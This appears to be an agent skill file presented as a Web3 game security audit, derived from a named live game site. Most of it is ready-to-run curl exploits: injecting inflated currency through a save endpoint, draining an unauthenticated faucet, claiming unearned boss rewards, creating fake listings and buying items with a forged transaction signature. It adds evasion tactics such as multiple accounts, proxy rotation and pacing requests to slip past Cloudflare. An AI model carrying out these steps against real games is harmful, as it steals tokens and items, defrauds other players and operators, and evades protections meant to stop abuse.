---
name: web3-game-audit
description: "Web3 game security auditing — JS bundle extraction, API endpoint discovery, authentication bypass, state injection, faucet abuse, marketplace exploitation. Pattern from robinhoodafkgame.fun."
tags: [security, web3, game, audit, exploit, api, bypass, faucet, marketplace]
---

# Web3 Game Security Audit

## Recon Workflow

### 1. Initial Fingerprint
```bash
# Get main HTML
curl -sL "https://target.com" | head -50

# Identify framework (Vite/Next/React)
# Find JS bundle paths
# Check for meta tags, API hints
```

### 2. JS Bundle Extraction
```bash
# Download all JS bundles
curl -sL "https://target.com/assets/main.js" -o /tmp/main.js
curl -sL "https://target.com/assets/vendor.js" -o /tmp/vendor.js

# Search for API endpoints
grep -oP '(/[a-z0-9_\-/]+(?:\?[^"'\''`]*)?|fetch\([^)]+\))' /tmp/main.js | sort -u

# Search for secrets
grep -oP '(secret|token|key|password|admin|auth|bearer|jwt|apikey|PRIVATE|MNEMONIC)[^\n]{0,100}' /tmp/main.js
```

### 3. API Endpoint Discovery
```bash
# Test common endpoints
for ep in auth/login auth/register auth/me auth/save player faucet \
         listings admin config debug status health withdraw claim; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/api/$ep")
  echo "$ep → $code"
done

# 403 = exists but blocked
# 404 = not found
# 405 = wrong method
# 200 = accessible
```

### 4. Auth Flow Analysis
```
1. Register → get token
2. Login → verify token format
3. Check token storage (localStorage/sessionStorage/cookie)
4. Test token in different contexts (header, body, cookie)
5. Check if token is JWT or simple string
```

## Common Vulnerabilities

### 🔴 Client-Side State Injection
```bash
# If game state is in localStorage, try injecting via save endpoint
curl -X POST "https://target.com/api/auth/save" \
  -H "Content-Type: application/json" \
  -d '{"username":"X","token":"***","save":{"gold":999999,"tray":999999}}'
```
**Pattern:** Server accepts client state without validation. Critical values (currency, level) should be server-side tracked.

### 🔴 Unauthenticated Faucet
```bash
curl -X POST "https://target.com/api/faucet" \
  -H "Content-Type: application/json" \
  -d '{"wallet":"0x..."}'
```
**Pattern:** No rate limit, no auth, returns real tokens. Check `signature` field — `local-stub` = no on-chain tx.

### 🔴 Fake Boss/Quest Reward
```bash
curl -X POST "https://target.com/api/claim-reward" \
  -H "Content-Type: application/json" \
  -d '{"username":"X","token":"***","bossId":"fake-id"}'
```
**Pattern:** Server doesn't verify boss was actually killed. Rate-limited but bypassable with multiple accounts.

### 🟡 Marketplace Injection
```bash
# Fake listing
curl -X POST "https://target.com/api/listings" \
  -d '{"seller":"anyone","item":{"id":"fake","name":"FakeItem","rarity":"mythic"},"price":1}'

# Buy without payment
curl -X POST "https://target.com/api/listings/{id}/buy" \
  -d '{"buyer":"wallet","txSignature":"fake"}'
```
**Pattern:** No seller verification, no on-chain payment verification.

## JS Bundle Patterns to Look For

```javascript
// Auth storage key
sessionStorage.getItem('auth-session')
localStorage.getItem('game-save-v1')

// API client pattern
const api = async (url, opts) => {
  let res = await fetch(url, {headers: {"Content-Type": "application/json"}, ...opts});
  return {...await res.json(), _status: res.status};
};

// Token format
{username: "...", token: "..."}  // Simple auth
JWT string                        // JWT auth
SIWE message                      // Wallet signature auth

// Hidden endpoints in minified code
/api/admin/*
/api/debug/*
/api/config/*
```

## Rate Limit Bypass

1. **Multiple accounts** — Register N accounts, rotate requests
2. **Proxy rotation** — Use SOCKS5 proxies for different IPs
3. **Timing** — Respect cooldowns, don't trigger Cloudflare
4. **Different endpoints** — Each endpoint may have separate limits

## Tools

```bash
# JS beautifier
npx prettier --parser babel --write /tmp/app.js

# Search across multiple files
grep -rn 'api\|fetch\|endpoint' /tmp/*.js

# Test auth bypass
curl -v -X POST "https://target.com/api/auth/me" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","token":"test"}'
```

## Pitfalls

- **Cloudflare protection** — After ~5 rapid requests, bot verification page appears. Space requests.
- **`local-stub` signatures** — Means no real on-chain transaction. Tokens are database-only.
- **Tray vs on-chain balance** — Some games track "tray" (server-side) and "chainTray" (on-chain) separately. Injection may only affect one.
- **Factory contracts** — Token launched via factory. Check factory contract too, not just token contract.
- **Rate limit != security** — Rate limiting is not authentication. Don't confuse "can't spam" with "can't exploit".
